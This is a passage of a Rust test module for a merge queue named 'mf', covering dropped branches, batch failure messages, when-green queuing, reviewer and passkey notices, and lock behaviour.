        assert_eq!(row["waits"][0]["text"], "Dropped: taken out of the queue by alex: it broke the build. Queue it again when ready.", "{row}");
        assert_eq!(row["waits"][0]["commit"], serde_json::Value::Null);
        // The places and the drops are read apart, so a row can be in both: queued, it has no drop.
        // Made here with an open entry older than the dropped one.
        db(&f.forge).unwrap().execute_batch("CREATE TEMP TABLE t AS SELECT * FROM merge_queue WHERE git_ref = 'refs/heads/agent/drop' ORDER BY id DESC LIMIT 1; UPDATE t SET id = 0, state = 'queued'; INSERT INTO merge_queue SELECT * FROM t; DROP TABLE t;").unwrap();
        let (row, _) = board_row(&f, "agent/drop");
        assert!(!row["merge_queue"].is_null() && row["dropped"].is_null(), "{row}");
    }

    #[test]
    fn a_push_since_the_judged_head_ends_its_drop() {
        // mf-pg06.8: the drop is kept against the head that was judged, not the branch as it is
        // when the drop is written.
        let f = fx();
        let head = f.commit("agent/late", Some("main"), "late");
        f.note_on(&head, "refs/heads/agent/late", "pass", 3, "2026-12-26T09:00:00Z");
        add(&f.forge, &f.owner, "r", &["agent/late".to_string()], false).unwrap();
        f.commit_file("main", Some("main"), "other", "main moved\n");
        step(&f.forge).unwrap();
        let judged = f.entry("agent/late").head.unwrap();
        let pushed = f.commit("agent/late", Some("agent/late"), "pushed since");
        own(&f.forge, &f.owner, "r", "agent/late", "it broke the build").unwrap();
        assert_eq!(f.entry("agent/late").head.as_deref(), Some(judged.as_str()));
        assert_ne!(judged, pushed);
        let (row, kinds) = board_row(&f, "agent/late");
        assert!(!kinds.contains(&"dropped".to_string()), "the new head was not judged: {row}");
    }

    #[test]
    fn a_merge_refused_for_open_threads_is_shown_on_the_candidate_the_branch_was_put_on() {
        let f = fx();
        f.commit_file("main", Some("main"), ".mf/policy.toml", "unresolved_threads_hold = true\n");
        let head = f.commit("agent/talk", Some("main"), "talk");
        f.note_on(&head, "refs/heads/agent/talk", "pass", 3, "2026-12-26T09:00:00Z");
        add(&f.forge, &f.owner, "r", &["agent/talk".to_string()], false).unwrap();
        f.forge.review_thread(&f.owner, "r", "agent/talk", crate::review::Act::Open { anchor: None, body: "a point".into() }).unwrap();
        f.commit_file("main", Some("main"), "other", "main moved\n");
        f.main_green();
        step(&f.forge).unwrap();
        let cand = f.entry("agent/talk").sha.unwrap();
        f.note_on(&cand, "refs/heads/agent/talk", "pass", 4, "2026-12-26T09:00:00Z");
        step(&f.forge).unwrap();
        let e = f.entry("agent/talk");
        assert_eq!((e.state.as_str(), e.head.as_deref()), ("dropped", Some(cand.as_str())), "{}", e.why);
        let (row, kinds) = board_row(&f, "agent/talk");
        assert!(kinds.contains(&"dropped".to_string()), "{row}");
    }

    #[test]
    fn a_queued_branch_the_batchs_run_doesnt_speak_for_says_where_it_stands() {
        // mf-pg06.8: the batch block is the queue's own (`batch_block`), from entries and notes.
        let f = fx();
        let gather = crate::waiting::gather::Repo::read(&f.forge, "r", Default::default(), Default::default());
        let entry = |n: usize, why: &str| {
            let sha = format!("{n:040}");
            Entry { repo: "r".into(), git_ref: format!("refs/heads/agent/b{n}"), by: "alex".into(), on_behalf_of: None, added: crate::base::now(), state: "rebased".into(), why: why.into(), sha: Some(sha.clone()), base: None, head: None, approved: Some(sha), retests: 0, died: 0, id: n as i64, first: false }
        };
        let note = |n: usize, status: &str, run: u64| -> (String, CiNote) {
            let sha = format!("{n:040}");
            let note = serde_json::from_value(serde_json::json!({ "status": status, "run": run, "sha": sha, "ref": format!("refs/heads/agent/b{n}"), "started": "2999-01-01T00:00:00Z", "log": "", "jobs": [] })).unwrap();
            (sha, note)
        };
        let said = |entries: &[Entry], notes: Vec<(String, CiNote)>, n: usize| {
            let rows: Vec<_> = entries.iter().enumerate().map(|(i, e)| ("r".to_string(), e.git_ref.clone(), i + 1, e.clone())).collect();
            let block = batch_block("r", &rows, &notes.into_iter().collect(), 4);
            let row = serde_json::json!({ "ref": format!("refs/heads/agent/b{n}"), "merge_queue": { "state": "rebased" } });
            let w = gather.row(&row, None, &block, &None);
            (w[0].kind, w[0].text.clone())
        };
        let three = [entry(1, ""), entry(2, ""), entry(3, "")];
        // The top's run failed and the lower ones are searched: run 63 tests #1.
        let notes = || vec![note(1, "running", 63), note(3, "fail", 62)];
        assert_eq!(said(&three, notes(), 1), ("in_batch", "Is in the batch under test (run 63).".to_string()));
        assert_eq!(said(&three, notes(), 2), ("batch_ahead", "Not in the run under test (run 63); it waits for the search of the failed batch to end.".to_string()));
        assert_eq!(said(&three, notes(), 3), ("failed", "A test run with it failed (run 62); mf is finding which branch broke it.".to_string()));
        // #1 passed and #2 failed on it: #2 is at fault, #1 merges, #3 goes again without #2.
        let notes = || vec![note(1, "pass", 63), note(2, "fail", 64)];
        assert_eq!(said(&three, notes(), 1), ("passed", "Its test run passed (run 63); the queue merges it next.".to_string()));
        assert_eq!(said(&three, notes(), 2), ("at_fault", "Its test run failed (run 64): the queue drops it.".to_string()));
        assert_eq!(said(&three, notes(), 3), ("batch_ahead", "A branch ahead broke the batch; it is tested again without that one.".to_string()));
        // One not stacked yet, behind the search, waits for it.
        let mut waiting = entry(4, "");
        waiting.state = "queued".into();
        let rows: Vec<_> = three.iter().chain([&waiting]).enumerate().map(|(i, e)| ("r".to_string(), e.git_ref.clone(), i + 1, e.clone())).collect();
        let block = batch_block("r", &rows, &[note(1, "running", 63), note(3, "fail", 62)].into_iter().collect(), 4);
        let row = serde_json::json!({ "ref": waiting.git_ref, "merge_queue": { "state": "queued" } });
        assert_eq!(gather.row(&row, None, &block, &None)[0].text, "Waits for the search of the failed batch ahead (run 63) to finish.");
        // What the queue says of an entry itself: a candidate run again, then held, after the
        // infrastructure errored.
        let ci = crate::ci_results::testing::MemoryCi::new();
        let mut e = entry(1, "");
        let errored: CiNote = serde_json::from_value(serde_json::json!({
            "status": "error", "run": 70, "sha": format!("{:040}", 1), "ref": e.git_ref, "started": "2999-01-01T00:00:00Z", "log": "",
            "jobs": [{ "job": "ci/test", "runs_on": "rust", "status": "error", "summary": "no box" }],
        }))
        .unwrap();
        ci.put(errored);
        let bare = f.bare.clone();
        for (tries, kind_text) in [(0, "Its test run errored on infrastructure (run 70); mf runs it again by itself."), (100, "Its test run keeps erroring on infrastructure (run 70); mf tries again by itself, or an owner can release it with mf queue release --rerun.")] {
            e.retests = tries;
            retry_infra(&f.forge, "r", &ci, &bare, &mut e).unwrap();
            assert_eq!(said(std::slice::from_ref(&e), vec![], 1), ("infra", kind_text.to_string()), "{}", e.why);
        }
        assert_eq!(said(&[entry(1, "its reviews can't be read (broken); waiting to try again")], vec![], 1).0, "reviews");
    }

    #[test]
    fn the_wait_for_a_due_branch_is_said_only_while_the_batch_still_waits_for_it() {
        // mf-pg06.8: the stretch's row stays when the linger ends early.
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "batch_linger_s = 180\n");
        {
            let c = db(&f.forge).unwrap();
            for i in 0..3 {
                crate::store::run_time_add(&c, "r", crate::store::RUN_BRANCH, 20, 1200, 100 + i).unwrap();
            }
        }
        f.commit("agent/batch", Some("main"), "batch");
        f.queue("agent/batch");
        let due = f.commit("agent/due", Some("main"), "due");
        f.note_on(&due, "refs/heads/agent/due", "running", 21, &ago(1000));
        add_when_green(&f.forge, &f.owner, "r", &["agent/due".to_string()]).unwrap();
        step(&f.forge).unwrap();
        assert_eq!(lingering_for(&f.forge, "r").map(|(b, _)| b).as_deref(), Some("agent/due"));
        // The branch's CI fails: nothing waits for it, though the stretch has time left.
        f.note_on(&due, "refs/heads/agent/due", "fail", 21, &ago(1000));
        assert_eq!(lingering_for(&f.forge, "r"), None);
        f.note_on(&due, "refs/heads/agent/due", "running", 21, &ago(1000));
        assert!(lingering_for(&f.forge, "r").is_some());
        let sql = |q: &str| {
            db(&f.forge).unwrap().execute(q, []).unwrap();
        };
        let now = chrono::Utc::now().timestamp();
        // Its time is over (long after the ordinary linger, so only the time says so).
        sql("UPDATE merge_queue SET added = '2000-01-01T00:00:00Z'");
        sql(&format!("UPDATE linger_stretched SET until = {}", now - 1));
        assert_eq!(lingering_for(&f.forge, "r"), None, "until is past");
        sql(&format!("UPDATE merge_queue SET added = '{}'", chrono::Utc::now().format("%Y-%m-%dT%H:%M:%SZ")));
        // The ordinary linger, 180 s from the newest branch, lasts longer than this stretch.
        sql(&format!("UPDATE linger_stretched SET until = {}", now + 30));
        assert_eq!(lingering_for(&f.forge, "r"), None, "the ordinary linger outlasts it");
        sql(&format!("UPDATE linger_stretched SET until = {}", now + 900));
        assert!(lingering_for(&f.forge, "r").is_some());
        // A branch moved to the front skips the linger.
        sql("UPDATE merge_queue SET first_at = 1");
        assert_eq!(lingering_for(&f.forge, "r"), None, "--first");
        sql("UPDATE merge_queue SET first_at = NULL");
        // A batch under test: a queued entry's candidate has a run.
        let tested = f.commit("agent/tested", Some("main"), "candidate");
        f.note_on(&tested, "refs/heads/agent/batch", "running", 22, &ago(1));
        sql(&format!("UPDATE merge_queue SET sha = '{tested}', added = '2000-01-01T00:00:00Z'"));
        assert_eq!(lingering_for(&f.forge, "r"), None, "a batch is under test");
        sql("UPDATE merge_queue SET sha = NULL");
        assert!(lingering_for(&f.forge, "r").is_some());
        // The when-green request is gone.
        let w = when_green_for(&f.forge, "r", "refs/heads/agent/due").unwrap().unwrap();
        take_when_green(&f.forge, "r", &w.git_ref, &w.sha).unwrap().unwrap();
        assert_eq!(lingering_for(&f.forge, "r"), None, "nobody asks for it any more");
        add_when_green(&f.forge, &f.owner, "r", &["agent/due".to_string()]).unwrap();
        assert!(lingering_for(&f.forge, "r").is_some());
        // Its head moved.
        f.commit("agent/due", Some("agent/due"), "more");
        assert_eq!(lingering_for(&f.forge, "r"), None);
    }

    #[test]
    fn a_batch_does_not_wait_for_a_branch_past_its_typical_time() {
        // mf-wbi.5: a running when-green branch past its typical time is not a reason to wait.
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "batch_linger_s = 180\n");
        {
            let c = db(&f.forge).unwrap();
            for i in 0..3 {
                crate::store::run_time_add(&c, "r", crate::store::RUN_BRANCH, 20, 1200, 100 + i).unwrap();
            }
        }
        f.commit("agent/batch", Some("main"), "batch");
        f.queue("agent/batch");
        let late_sha = f.commit("agent/late", Some("main"), "late");
        // Started 2000s ago with a 1200s typical run: already past its typical time.
        f.note_on(&late_sha, "refs/heads/agent/late", "running", 23, &ago(2000));
        add_when_green(&f.forge, &f.owner, "r", &["agent/late".to_string()]).unwrap();
        let c = db(&f.forge).unwrap();
        c.execute("UPDATE merge_queue SET added = '2000-01-01T00:00:00Z' WHERE repo = 'r' AND git_ref = 'refs/heads/agent/batch'", []).unwrap();
        step(&f.forge).unwrap();
        let b = f.entry("agent/batch");
        assert_eq!(f.spooled(b.sha.as_deref().unwrap()), 1, "it does not wait for a late run: {}", b.why);
        let n: i64 = c.query_row("SELECT COUNT(*) FROM linger_stretched", [], |r| r.get(0)).unwrap();
        assert_eq!(n, 0, "nothing was stretched");
    }

    #[test]
    fn an_approve_in_a_reviewer_repo_queues_a_running_head_when_ci_passes() {
        // mf-wbi.4: in a repo with reviewers, an approve also records a --when-green request for
        // the approved head; the branch queues the moment that head's own CI passes. --no-queue
        // opts out. The queue says "queues when green" while it waits.
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        let sha = f.commit("agent/mf-40-wg", Some("main"), "work");
        f.forge.review(&f.owner, "r", "agent/mf-40-wg", "approve", None).unwrap();
        let reqs = when_green_requests(&f.forge).unwrap();
        assert_eq!(reqs.len(), 1, "approve recorded a --when-green request: {reqs:?}");
        assert_eq!((reqs[0].git_ref.as_str(), reqs[0].sha.as_str(), reqs[0].by.as_str()), ("refs/heads/agent/mf-40-wg", sha.as_str(), "alex"), "{reqs:?}");
        let row = f.forge.queue(Some("r")).unwrap().as_array().unwrap().iter().find(|b| b["ref"] == "refs/heads/agent/mf-40-wg").cloned().unwrap();
        assert_eq!(row["waiting_on"].as_str(), Some("ci"), "{row}");
        let why = row["why"].as_str().unwrap_or("");
        assert!(why.starts_with("queues when green (asked by alex at ") && why.ends_with(')'), "{row}");
        let text = crate::client::queue::queue_by_state(&f.forge.queue(Some("r")).unwrap());
        assert!(text.contains("queues when green"), "the text queue says it too: {text}");
        // Its CI passes: the queue read's sweep applies the request and queues the branch.
        f.note_on(&sha, "refs/heads/agent/mf-40-wg", "pass", 20, "2026-12-17T10:00:00Z");
        read_queue_until_when_green_applied(&f.forge);
        assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request is done");
        let e = f.entry("agent/mf-40-wg");
        assert_eq!((e.git_ref.as_str(), e.state.as_str()), ("refs/heads/agent/mf-40-wg", "queued"), "{e:?}");
        // --no-queue records no request (here its CI is still unrun) and queues nothing.
        let noq = f.commit("agent/mf-41-noq", Some("main"), "noq");
        f.forge.review_with_queue(&f.owner, "r", "agent/mf-41-noq", "approve", None, true).unwrap();
        assert!(when_green_requests(&f.forge).unwrap().iter().all(|w| w.git_ref != "refs/heads/agent/mf-41-noq"), "no request with --no-queue");
        f.note_on(&noq, "refs/heads/agent/mf-41-noq", "pass", 21, "2026-12-17T10:05:00Z");
        let _ = f.forge.queue(Some("r")).unwrap();
        assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != "refs/heads/agent/mf-41-noq"), "no --no-queue branch was queued");
    }

    #[test]
    fn an_approved_green_unqueued_branch_tells_its_own_reviewer_once_after_the_wait() {
        // mf-wbi.4: the sweep tells the branch's own reviewer (its first verdict's session,
        // mf-dlf.8: never a standing one) once per head after an approved branch has been green and
        // unqueued for 15 minutes, and never on every queue tick; a fresh one waits.
        let f = fx();
        let (url, got) = crate::testfx::fake_gateway();
        std::fs::write(&f.forge.root.config, format!("[wake]\ngateway = \"{url}\"\n")).unwrap();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        crate::store::identity_set(&c, "rev1", crate::wake::WICKET, "spiffe://t/z/wicket-review/a/rev1").unwrap();
        let branch = "agent/mf-42-green";
        let sha = f.commit(branch, Some("main"), "work");
        f.note_on(&sha, "refs/heads/agent/mf-42-green", "pass", 22, "2026-12-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", branch, "approve", None, true).unwrap();
        crate::store::set_branch_caller(&c, "r", "refs/heads/agent/mf-42-green", "reviewer", "spiffe://t/z/dev-reviewer/a/rev-42", None, true).unwrap();
        // An old one nobody's reviewer ever answered (no recorded reviewer): no standing reviewer hears.
        let orphan = f.commit("agent/mf-42-orphan", Some("main"), "orphan");
        f.note_on(&orphan, "refs/heads/agent/mf-42-orphan", "pass", 24, "2026-12-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", "agent/mf-42-orphan", "approve", None, true).unwrap();
        // A fresh approved green unqueued branch is not told yet.
        let fresh_branch = "agent/mf-42-fresh";
        let fresh = f.commit(fresh_branch, Some("main"), "fresh");
        f.note_on(&fresh, "refs/heads/agent/mf-42-fresh", "pass", 23, &crate::base::now());
        f.forge.review_with_queue(&f.owner, "r", fresh_branch, "approve", None, true).unwrap();
        let _ = f.forge.queue(Some("r")).unwrap();
        let sent = crate::testfx::messages(&got, 1);
        assert_eq!(sent.len(), 1, "only the old branch was told: {sent:?}");
        assert_eq!(sent[0]["to"], "spiffe://t/z/dev-reviewer/a/rev-42", "{sent:?}");
        let b = &sent[0]["body"];
        assert_eq!((b["repo"].as_str(), b["branch"].as_str(), b["sha"].as_str()), (Some("r"), Some(branch), Some(sha.as_str())), "{b}");
        assert_eq!(b["kind"].as_str(), Some("merge_ready"), "{b}");
        let why = b["why"].as_str().unwrap_or("");
        assert_eq!(why, format!("approved and green, not queued: {branch}"), "{b}");
        assert!(b["text"].as_str().unwrap_or("").contains(&format!("approved and green, not queued: {branch}")), "{b}");
        // Every later tick stays quiet for that head.
        let _ = f.forge.queue(Some("r")).unwrap();
        let _ = f.forge.queue(Some("r")).unwrap();
        std::thread::sleep(std::time::Duration::from_millis(300));
        assert_eq!(got.lock().unwrap().len(), 1, "once per head, not every tick: {:?}", got.lock().unwrap());
    }

    #[test]
    fn an_approved_green_passkey_branch_tells_the_repo_watchers_and_mf_owners_once() {
        // mf-wbi.4: instead of the reviewers, a branch whose merge changes human-only paths tells
        // main_watchers and [wake] owners, with a branch link; the queue page/text says "needs a
        // passkey"; it is told once per head and the branch row explains the wait.
        let f = fx();
        let (url, got) = crate::testfx::fake_gateway();
        std::fs::write(&f.forge.root.config, format!("[wake]\ngateway = \"{url}\"\nowners = [\"alex\"]\n")).unwrap();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\nmain_watchers = [\"watcher\"]\n");
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        for (actor, id) in [
            ("rev1", "spiffe://t/z/wicket-review/a/rev1"),
            ("watcher", "spiffe://t/z/wicket-watch/a/watcher"),
            ("alex", "spiffe://t/z/wicket-owner/a/alex"),
        ] {
            crate::store::identity_set(&c, actor, crate::wake::WICKET, id).unwrap();
        }
        let branch = "agent/mf-43-key";
        let sha = f.commit_file(branch, Some("main"), ".mf/policy.toml", "human_only = [\".mf/workflows/**\"]\n");
        f.note_on(&sha, "refs/heads/agent/mf-43-key", "pass", 24, "2026-12-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", branch, "approve", None, true).unwrap();
        let _ = f.forge.queue(Some("r")).unwrap();
        let sent = crate::testfx::messages(&got, 2);
        let mut to: Vec<&str> = sent.iter().filter_map(|m| m["to"].as_str()).collect();
        to.sort();
        assert_eq!(to, ["spiffe://t/z/wicket-owner/a/alex", "spiffe://t/z/wicket-watch/a/watcher"], "the watchers and mf owners, not the reviewer: {sent:?}");
        for m in &sent {
            let b = &m["body"];
            assert_eq!((b["kind"].as_str(), b["needs"].as_str(), b["branch"].as_str(), b["sha"].as_str()), (Some("needs_passkey"), Some("passkey"), Some(branch), Some(sha.as_str())), "{b}");
            let why = b["why"].as_str().unwrap_or("");
            assert!(why.starts_with(&format!("needs your passkey to merge: {branch} ")), "{b}");
            let link = b["link"].as_str().unwrap_or("");
            assert!(link.contains(&format!("/ui/review/r/{branch}")), "{b}");
            assert!(why.ends_with(link), "{b}");
            assert_eq!(b["human_only"], serde_json::json!([".mf/policy.toml"]), "{b}");
        }
        let row = f.forge.queue(Some("r")).unwrap().as_array().unwrap().iter().find(|b| b["ref"] == "refs/heads/agent/mf-43-key").cloned().unwrap();
        assert_eq!((row["waiting_on"].as_str(), row["why"].as_str()), (Some("merge"), Some("needs a passkey")), "{row}");
        let text = crate::client::queue::queue_by_state(&f.forge.queue(Some("r")).unwrap());
        assert!(text.contains("needs a passkey"), "the text queue says it too: {text}");
        let _ = f.forge.queue(Some("r")).unwrap();
        std::thread::sleep(std::time::Duration::from_millis(300));
        assert_eq!(got.lock().unwrap().len(), 2, "once per head: {:?}", got.lock().unwrap());
    }

    #[test]
    fn a_queue_read_does_not_wait_for_the_merge_queues_step_lock() {
        // mf-wbi.4 review: sweep_merge_ready took FILE, which step holds for its whole pass, so
        // every queue read queued behind it. A queue read must return while FILE is held.
        let f = fx();
        let (held_tx, held_rx) = std::sync::mpsc::channel();
        let (release_tx, release_rx) = std::sync::mpsc::channel::<()>();
        let holder = std::thread::spawn(move || {
            let _g = FILE.lock().unwrap();
            held_tx.send(()).unwrap();
            let _ = release_rx.recv();
        });
        held_rx.recv().unwrap();
        let (done_tx, done_rx) = std::sync::mpsc::channel();
        std::thread::scope(|s| {
            s.spawn(|| {
                let ok = f.forge.queue_for(Some("r"), "alex").is_ok() && f.forge.queue(Some("r")).is_ok();
                done_tx.send(ok).unwrap();
            });
            // FILE stays held until this wait ends, so a read that waited for it could never send
            // before the deadline: the deadline only bounds how long the failure takes. 5 s was a
            // timing check that load broke (mf-6mp0: 8.3 s in CI run 5872, and run 6015), though
            // these reads never take FILE.
            let waited = done_rx.recv_timeout(Duration::from_secs(60));
            release_tx.send(()).unwrap();
            match waited {
                Ok(true) => {}
                Ok(false) => panic!("a queue read failed"),
                Err(_) => panic!("a queue read waited for the merge queue's step lock"),
            }
        });
        holder.join().unwrap();
    }

    #[test]
    fn a_queue_read_leaves_a_due_when_green_request_to_the_worker_while_step_holds_the_lock() {
        // mf-6mp0: a queue read that applied a --when-green request whose CI had passed queued its
        // head under FILE, so the read waited for step's whole pass. It now leaves the request
        // while FILE is held, and the worker's tick after the step queues it, with no later read
        // and no CI event.
        let f = fx();
        let passed = f.commit("agent/wg", Some("main"), "wg");
        f.note_on(&passed, "refs/heads/agent/wg", "pass", 31, "2026-12-13T21:00:00Z");
        db(&f.forge)
            .unwrap()
            .execute(
                "INSERT INTO when_green (repo, git_ref, sha, by, on_behalf_of, at) VALUES ('r', 'refs/heads/agent/wg', ?1, 'alex', NULL, '2026-12-13T21:01:00Z')",
                rusqlite::params![passed],
            )
            .unwrap();
        let (held_tx, held_rx) = std::sync::mpsc::channel();
        let (release_tx, release_rx) = std::sync::mpsc::channel::<()>();
        let holder = std::thread::spawn(move || {
            let _g = FILE.lock().unwrap();
            held_tx.send(()).unwrap();
            let _ = release_rx.recv();
        });
        held_rx.recv().unwrap();
        let (done_tx, done_rx) = std::sync::mpsc::channel();
        std::thread::scope(|s| {
            s.spawn(|| done_tx.send(f.forge.queue(Some("r")).is_ok()).unwrap());
            // As above: FILE is held until this wait ends, so a read that waited never sends.
            let waited = done_rx.recv_timeout(Duration::from_secs(60));
            release_tx.send(()).unwrap();
            assert_eq!(waited, Ok(true), "a queue read with a due --when-green request waited for the step lock");
        });
        holder.join().unwrap();
        assert_eq!(when_green_requests(&f.forge).unwrap().len(), 1, "the read left the request in place");
        assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != "refs/heads/agent/wg"), "nothing queued while FILE was held");
        sweep_when_green_all(&f.forge).unwrap();
        assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the worker's tick applied it");
        let e = f.entry("agent/wg");
        assert_eq!(e.state, "queued", "the passed head was queued by the tick: {e:?}");
    }

    #[test]
    fn a_repo_whose_when_green_sweep_fails_does_not_hold_up_the_next() {
        // mf-id0z: sweep_when_green_all returned at the first repo that errored, so a repo sorted
        // after it waited while the error lasted. Repo "a" (sorted first) has no repository.
        let f = fx();
        let passed = f.commit("agent/wg", Some("main"), "wg");
        f.note_on(&passed, "refs/heads/agent/wg", "pass", 31, "2026-12-13T21:00:00Z");
        let c = db(&f.forge).unwrap();
        for repo in ["a", "r"] {
            c.execute(
                "INSERT INTO when_green (repo, git_ref, sha, by, on_behalf_of, at) VALUES (?1, 'refs/heads/agent/wg', ?2, 'alex', NULL, '2026-12-13T21:01:00Z')",
                rusqlite::params![repo, passed],
            )
            .unwrap();
        }
        let swept = sweep_when_green_all(&f.forge);
        assert_eq!(f.entry("agent/wg").state, "queued", "repo r's due request was applied in the same pass");
        let err = swept.expect_err("repo a's error is said");
        assert!(format!("{err:#}").starts_with("a: "), "it names the repo: {err:#}");
        assert!(when_green_requests(&f.forge).unwrap().iter().all(|w| w.repo == "a"), "only repo a's request is left");
    }

    #[test]
    fn an_issue_filtered_queue_read_leaves_other_issues_when_green_requests_alone() {
        // mf-vknc: `mf resolve`'s read (queue_issue) gave the --when-green sweep only the issue's
        // branches as heads, so every other issue's request lapsed as "its branch is gone".
        let f = fx();
        let mine = f.commit("agent/mf-41-mine", Some("main"), "mine");
        let other = f.commit("agent/mf-42-other", Some("main"), "other");
        let c = db(&f.forge).unwrap();
        for (branch, sha) in [("agent/mf-41-mine", &mine), ("agent/mf-42-other", &other)] {
            c.execute(
                "INSERT INTO when_green (repo, git_ref, sha, by, on_behalf_of, at) VALUES ('r', ?1, ?2, 'alex', NULL, '2026-12-13T21:01:00Z')",
                rusqlite::params![format!("refs/heads/{branch}"), sha],
            )
            .unwrap();
        }
        let _ = f.forge.queue_issue(Some("r"), "mf-41").unwrap();
        let left: Vec<String> = when_green_requests(&f.forge).unwrap().into_iter().map(|w| w.git_ref).collect();
        assert!(left.contains(&"refs/heads/agent/mf-42-other".to_string()), "another issue's request stays: {left:?}");
        assert!(left.contains(&"refs/heads/agent/mf-41-mine".to_string()), "the issue's own pending request stays: {left:?}");
        // And it still does its job: when the other branch's CI passes, it is queued.
        f.note_on(&other, "refs/heads/agent/mf-42-other", "pass", 33, "2026-12-13T21:02:00Z");
        let queued = when_green_ci(&f.forge, "r", "refs/heads/agent/mf-42-other", &other, "pass").unwrap();
        assert!(queued.is_some(), "the surviving request queues the branch once its CI passes");
        assert_eq!(f.entry("agent/mf-42-other").state, "queued");
    }

    #[test]
    fn a_policy_that_cant_be_read_tells_no_one_the_branch_is_merge_ready() {
        // mf-zyms: the sweep read a failed policy read as "no human-only paths" and told the
        // reviewers a branch that needs a passkey was ready. It now skips the head.
        let f = fx();
        let (url, got) = crate::testfx::fake_gateway();
        std::fs::write(&f.forge.root.config, format!("[wake]\ngateway = \"{url}\"\nowners = [\"alex\"]\n")).unwrap();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        f.commit_file("main", Some("main"), crate::policy::PATH, "human_only = [\".mf/workflows/**\"]\n");
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        for (actor, id) in [("rev1", "spiffe://t/z/wicket-review/a/rev1"), ("alex", "spiffe://t/z/wicket-owner/a/alex")] {
            crate::store::identity_set(&c, actor, crate::wake::WICKET, id).unwrap();
        }
        let branch = "agent/mf-46-wf";
        let full = format!("refs/heads/{branch}");
        let sha = f.commit_file(branch, Some("main"), ".mf/workflows/ci.yml", "jobs: {}\n");
        f.note_on(&sha, &full, "pass", 26, "2026-12-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", branch, "approve", None, true).unwrap();
        // The branch's own reviewer session, whom a merge-ready notice goes to (mf-dlf.8).
        crate::store::set_branch_caller(&c, "r", &full, "reviewer", "spiffe://t/z/wicket-review/a/rev1", None, false).unwrap();
        // What the queue read gathers, read while git is well.
        let main = crate::git::resolve(&f.bare, MAIN).unwrap();
        let note: crate::base::CiNote = serde_json::from_str(&crate::git::note_show(&f.bare, crate::base::CI_NOTES, &sha).unwrap().unwrap()).unwrap();
        let ci = std::collections::HashMap::from([(sha.clone(), note)]);
        let reviews = std::collections::HashMap::from([(sha.clone(), f.forge.reviews(&f.bare, &sha).unwrap())]);
        let conf = crate::repoconf::RepoConfig::load(&f.bare).unwrap();
        let branches = vec![(full.clone(), sha.clone())];
        {
            // Only main's policy can't be read; the repo's config and the rest still can.
            let _k = crate::git_reads::tests::kill_readers_on_contents_of(&f.bare, crate::policy::PATH);
            sweep_merge_ready(&f.forge, "r", &f.bare, main.as_deref(), &conf, &branches, &ci, &reviews).unwrap();
        }
        std::thread::sleep(std::time::Duration::from_millis(500));
        assert!(got.lock().unwrap().is_empty(), "no one was told anything: {:?}", got.lock().unwrap());
        assert!(!crate::store::merge_ready_told(&c, "r", &full, &sha).unwrap(), "the head is left to be tried again");
    }

    #[test]
    fn a_merge_ready_notice_that_cannot_be_sent_is_not_retried_on_every_read() {
        // mf-wbi.4 review: with no gateway the notice cannot be sent; without remembering the
        // attempt, every later queue read repeats human_only_changes and a send for that head.
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        let branch = "agent/mf-44-nogw";
        let sha = f.commit(branch, Some("main"), "work");
        f.note_on(&sha, "refs/heads/agent/mf-44-nogw", "pass", 25, "2026-12-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", branch, "approve", None, true).unwrap();
        let _ = f.forge.queue(Some("r")).unwrap();
        assert_eq!(human_only_checks(), 1, "the first read tried the head");
        let _ = f.forge.queue(Some("r")).unwrap();
        let _ = f.forge.queue_for(Some("r"), "alex").unwrap();
        assert_eq!(human_only_checks(), 1, "an unsent notice is not retried on every read");
    }

    #[test]
    fn an_approve_of_a_human_only_branch_records_a_request_and_asks_for_the_passkey() {
        // mf-sxdi.1: approving a branch that needs a passkey records a --when-green request, and
        // the queue holds it: no entry until the passkey approval exists.
        let f = fx();
        enrol_alex(&f);
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        let branch = "agent/mf-45-key";
        let sha = f.commit_file(branch, Some("main"), ".mf/policy.toml", "human_only = [\".mf/workflows/**\"]\n");
        f.note_on(&sha, "refs/heads/agent/mf-45-key", "pass", 3, "2999-01-01T00:00:00Z");
        f.forge.review(&f.owner, "r", branch, "approve", None).unwrap();
        assert!(when_green_requests(&f.forge).unwrap().iter().any(|w| w.git_ref == format!("refs/heads/{branch}")), "a request waits for the passkey");
        assert!(load(&f.forge).unwrap().iter().all(|e| e.git_ref != format!("refs/heads/{branch}")), "not queued");
        assert_eq!(waiting_passkeys(&f), 1, "one approval asked");
    }

    /// How many passkey approvals wait for alex.
    fn waiting_passkeys(f: &crate::testfx::Fx) -> i64 {
        crate::store::open(&f.forge.root.dir).unwrap().query_row("SELECT COUNT(*) FROM approvals WHERE state = 'waiting' AND ended IS NULL", [], |r| r.get(0)).unwrap()
    }

    /// The passkey approval waiting for a head's merge, by the action text: approved by the person.
    fn passkey_approved(f: &crate::testfx::Fx, full: &str, sha: &str) {
        let paths = crate::policy::human_only_changes(&f.bare, git::resolve(&f.bare, MAIN).unwrap().as_deref(), sha).unwrap();
        let main = git::resolve(&f.bare, MAIN).unwrap();
        let action = crate::policy::merge_action("r", full, sha, &paths, &crate::policy::protected_digest(&f.bare, main.as_deref(), sha, &paths).unwrap());
        let n = crate::store::open(&f.forge.root.dir).unwrap().execute("UPDATE approvals SET state = 'approved' WHERE action = ?1", [&action]).unwrap();
